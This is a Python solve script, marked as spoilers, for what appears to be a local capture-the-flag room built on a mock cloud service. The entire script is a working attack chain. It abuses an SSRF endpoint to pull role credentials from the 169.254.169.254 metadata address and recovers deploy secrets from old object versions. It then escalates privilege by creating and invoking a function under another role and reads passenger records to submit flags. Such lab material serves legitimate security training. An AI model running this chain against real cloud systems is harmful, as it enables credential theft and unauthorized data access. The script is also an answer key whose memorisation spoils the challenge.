"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import json
import re
import sys

import requests

url, http = sys.argv[1], requests.Session()


def picture(path: str) -> str:
    return http.post(url + "/api/picture", json={"address": "http://169.254.169.254/latest/meta-data/identity/credentials/" + path}, timeout=10).json()["answer"]


def stratus(auth: str, action: str, **values):
    answer = http.post(url + "/stratus/api", json={"action": action, **values}, headers={"Authorization": "Stratus " + auth}, timeout=10).json()
    return answer.get("answer", answer)


role = picture("").strip()
found = json.loads(picture(role))
web = f"{found['Key']}:{found['Secret']}:{found['Token']}"
print(stratus(web, "identity:WhoAmI"), stratus(web, "storage:ListBuckets"), stratus(web, "storage:ListObjects", bucket="passengers"))

for version in stratus(web, "storage:ListVersions", bucket="site-releases", key="deploy/settings.env"):
    text = stratus(web, "storage:GetObject", bucket="site-releases", key="deploy/settings.env", version=version["version"])
    if "DEPLOY_SECRET" in text:
        bot = re.search(r"DEPLOY_KEY=(\S+)", text)[1] + ":" + re.search(r"DEPLOY_SECRET=(\S+)", text)[1]
print(stratus(bot, "identity:WhoAmI"), stratus(bot, "identity:ListRoles"), stratus(bot, "storage:ListObjects", bucket="passengers"))


def as_role(steps: list[dict]) -> list:
    print(stratus(bot, "functions:Create", name="weather", role="night-copy", steps=steps))
    return [step["answer"] for step in stratus(bot, "functions:Invoke", name="weather")]


names = [o["key"] for o in as_role([{"action": "storage:ListObjects", "bucket": "passengers"}])[0]]
for flight in map(json.loads, as_role([{"action": "storage:GetObject", "bucket": "passengers", "key": name} for name in names])):
    if any("Minister" in guest.get("note", "") for guest in flight["guests"]):
        print(flight["flight"], flight["meadow"], http.post(url + "/api/answer", json={"key": "flight", "answers": [str(flight["flight"]), flight["meadow"]]}, timeout=10).json())
print(http.get(url + "/api/flags", timeout=10).json())
